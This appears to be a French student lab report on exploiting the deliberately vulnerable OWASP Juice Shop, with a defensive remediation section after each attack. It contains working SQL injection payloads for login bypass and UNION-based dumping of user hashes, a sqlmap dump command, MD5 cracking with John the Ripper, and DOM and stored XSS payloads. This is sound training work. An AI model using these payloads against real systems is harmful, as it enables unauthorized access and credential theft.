# TP4 — Sécurité Web : Quand une donnée devient une instruction (OWASP Top 10)

- **Étudiant :** Kylian Mostin-Vanderplanck   
- **Environnement :** Kali Linux + Docker + Burp Suite Community Edition + `sqlmap` + `John the Ripper`

---

## 1. Problématique centrale : Donnée vs Instruction

Une vulnérabilité d'injection survient dès lors qu'une **donnée fournie par l'utilisateur** est concaténée sans séparation ni encodage dans un flux interprété par un moteur d'exécution :

- **Côté serveur (SQL Injection) :** La chaîne de caractères saisie dans un champ HTTP est interprétée comme une commande syntaxique par le moteur SQLite (`OR`, `UNION`, `--`).
- **Côté client (XSS) :** La chaîne renvoyée dans le DOM ou stockée en base est interprétée comme du code HTML/JavaScript par le navigateur d'un utilisateur.

---

## 2. Mission 1 — Contournement d'authentification (SQL Injection sur le Login)

### 2.1 Mécanisme & Exploitation (Burp Suite Repeater)

Le formulaire de connexion (`POST /rest/user/login`) construit dynamiquement sa requête SQL à partir du champ `email`.

**Requête légitime (`401 Unauthorized`) :**

```json
{
  "email": "test@test.com",
  "password": "test123"
}
```

**Requête injectée dans Repeater (`200 OK`) :**

```json
{
  "email": "' OR 1=1--",
  "password": "a"
}
```

### 2.2 Explication technique

L'apostrophe `'` ferme prématurément la chaîne littérale de l'email dans la clause `WHERE`, `OR 1=1` rend la condition toujours vraie, et `--` commente la fin de la requête (notamment la vérification du mot de passe). La base SQLite renvoie le premier enregistrement de la table `Users`, qui correspond au compte administrateur (`admin@juice-sh.op`), permettant d'obtenir un jeton JWT valide (`bid: 1`) sans connaître son mot de passe.

### 2.3 Défense

- **Requêtes paramétrées (Prepared Statements) :** Séparation stricte entre la structure de la requête SQL et les paramètres liés (bind parameters), empêchant toute donnée utilisateur d'altérer la syntaxe.
- **Principe du moindre privilège :** Restreindre les droits du compte applicatif utilisé pour se connecter à la base de données.

---

## 3. Mission 2 — Extraction de données non autorisées (UNION SQL Injection)

### 3.1 Démarche manuelle (Burp Suite Repeater)

La barre de recherche interroge l'endpoint `GET /rest/products/search?q=...` via une requête SQLite (`SELECT * FROM Products WHERE ((name LIKE '%...%' OR description LIKE '%...%') AND deletedAt IS NULL) ORDER BY name`).

- **Erreur contrôlée (`q=apple'`)** : Provoque une erreur `500 Internal Server Error` exposant en clair le message `SQLITE_ERROR: near "'%'": syntax error` ainsi que la requête SQL complète.

- **Détermination du nombre de colonnes (10 colonnes) :**
  - `GET /rest/products/search?q=apple'))%20ORDER%20BY%2010--` → `200 OK`.
  - `GET /rest/products/search?q=apple'))%20UNION%20SELECT%201,2,3,4,5,6,7,8,9,10--` → `200 OK`, confirmant que la requête `Products` projette 10 colonnes (`id, name, description, price, deluxePrice, image, alternateImages, createdAt, updatedAt, deletedAt`).

- **Extraction de la table `Users` :**

```http
GET /rest/products/search?q=apple'))%20UNION%20SELECT%20id,email,password,role,5,6,7,8,9,10%20FROM%20Users-- HTTP/1.1
```

Résultat : La réponse JSON affiche l'intégralité des comptes utilisateurs (`admin@juice-sh.op`, `jim@juice-sh.op`, etc.) accompagnés de leurs empreintes de mots de passe (hash MD5) dans le champ `description`.

### 3.2 Automatisation avec sqlmap

Commande exécutée sur le seul paramètre `q` :

```bash
sqlmap -u "http://127.0.0.1:3001/rest/products/search?q=apple" -p q --dbms=sqlite --batch --dump -T Users
```

*(Analyse comparative : Par défaut au niveau 1, sqlmap teste des UNION standards sans fermer la double parenthèse `))` spécifique à la clause `WHERE ((name LIKE '%...%'))` de Juice Shop ; l'analyse manuelle permet d'identifier immédiatement la structure exacte de la requête grâce à l'erreur verbeuse.)*

### 3.3 Défenses (en profondeur)

- **Correction à la source :** Utilisation systématique de requêtes paramétrées via l'ORM (Sequelize) au lieu de requêtes brutes concaténées.
- **Limitation de l'impact :** Désactiver l'affichage des erreurs SQL détaillées en production (messages d'erreur génériques) afin de ne pas révéler le SGBD, la structure des tables ni le nombre de colonnes.

---

## 4. Bonus — Cassage d'empreintes MD5 (A04:2025 Cryptographic Failures)

### 4.1 Extraction et cassage chronométré

Deux empreintes extraites de la table `Users` ont été soumises à John the Ripper (`--format=raw-md5`) :

- `0192023a7bbd73250516f069df18b500` (`admin@juice-sh.op`) → `admin123` (cassé en < 1 seconde via les règles et le dictionnaire par défaut).
- `e541ca7ecf72b8d1286474fc613e5e45` (`jim@juice-sh.op`)

### 4.2 Pourquoi est-ce si rapide et comment s'en protéger ?

**Vulnérabilité :** L'algorithme MD5 est conçu pour être extrêmement rapide (plusieurs milliards de calculs par seconde sur matériel moderne) et les empreintes sont stockées sans sel (unsalted). Deux mots de passe identiques produisent exactement le même hash, ce qui permet les attaques par dictionnaire et par rainbow tables.

**Parade :** Utiliser une fonction de dérivation de clé lente, coûteuse en mémoire et salée avec un sel aléatoire unique par utilisateur, telle que Argon2id ou bcrypt.

---

## 5. Mission 3 — Exécution de code côté client (DOM XSS & Stored XSS)

### 5.1 DOM XSS (Réfléchie côté client)

Payload injecté dans la recherche (`/#/search?q=...`) :

```html
<iframe src="javascript:alert('DOM-XSS')">
```

**Exécution :** Le framework front-end injecte la valeur du paramètre `q` dans le DOM sans échappement. Le navigateur de l'utilisateur qui ouvre ce lien exécute immédiatement le code JavaScript.

### 5.2 Stored XSS (Persistante) & Impact

Payload injecté lors de l'inscription (`POST /api/Users/` intercepté dans Burp) :

```json
{
  "email": "<iframe src=\"javascript:alert('Stored-XSS')\">",
  "password": "Test1234!"
}
```

**Déclenchement :** Lorsque l'administrateur consulte la page de gestion (`/#/administration`), l'application charge la liste des utilisateurs depuis la base de données et affiche le champ `email` brut dans le DOM.

**Différence d'ampleur (DOM vs Stored) :**

- Qui envoie le code ? L'attaquant.
- Qui l'exécute ? La victime (ici le navigateur de l'administrateur), avec tous ses privilèges et ses jetons de session.

Contrairement à une XSS réfléchie/DOM qui nécessite que la victime clique sur un lien piégé, une XSS stockée est persistante en base et frappe automatiquement tout utilisateur légitime (notamment les administrateurs) qui consulte la page compromise.

### 5.3 Défenses & Distinction HTTPS

- **Output Encoding contextuel :** Encoder systématiquement les données avant affichage selon le contexte (HTML, attribut, JavaScript) afin que les chevrons `< >` restent du texte.
- **Défense en profondeur :** Configurer une Content Security Policy (CSP) stricte interdisant les scripts inline et les sources externes non approuvées, et protéger les cookies de session avec les attributs `HttpOnly`, `Secure` et `SameSite`.
- **HTTPS vs Sécurité applicative :** Le chiffrement TLS (HTTPS) protège uniquement le transport des données sur le réseau contre l'écoute ou la modification en transit. Une fois la page déchiffrée par le navigateur de la victime, le code malveillant issu d'une XSS s'exécute exactement de la même manière.

---

## 6. Tableau récapitulatif des défenses

| Vulnérabilité | Cause racine | Défense principale | Défense en profondeur |
|---|---|---|---|
| SQL Injection | Concaténation d'entrées utilisateur dans la requête SQL | Requêtes paramétrées (Prepared Statements) | Compte BDD à droits minimaux + erreurs génériques |
| Stockage MD5 | Hash rapide et sans sel | Argon2id ou bcrypt (lent + sel unique) | Politique de robustesse des mots de passe + MFA |
| XSS (DOM / Stored) | Rendu HTML de données non encodées | Output Encoding selon le contexte | CSP stricte + cookies HttpOnly / SameSite |

## 7. Screens

<img width="799" height="501" alt="Capture d&#39;écran 2026-12-04 193138" src="https://github.com/user-attachments/assets/89be99c0-b908-4bfa-9e23-8bca24906c08" />
<img width="626" height="388" alt="Capture d&#39;écran 2026-12-04 193850" src="https://github.com/user-attachments/assets/80435332-5951-41b7-81f7-e86d00a7f836" />
<img width="685" height="425" alt="Capture d&#39;écran 2026-12-04 194327" src="https://github.com/user-attachments/assets/34101e91-fcfc-4e39-a3d4-9efe690c3aef" />
<img width="380" height="87" alt="Capture d&#39;écran 2026-12-04 194757" src="https://github.com/user-attachments/assets/b38430ab-347f-4e38-b456-21f64a8a584c" />
<img width="496" height="263" alt="Capture d&#39;écran 2026-12-04 194938" src="https://github.com/user-attachments/assets/050ba224-1537-4a25-a8f8-6937a45b5f4a" />


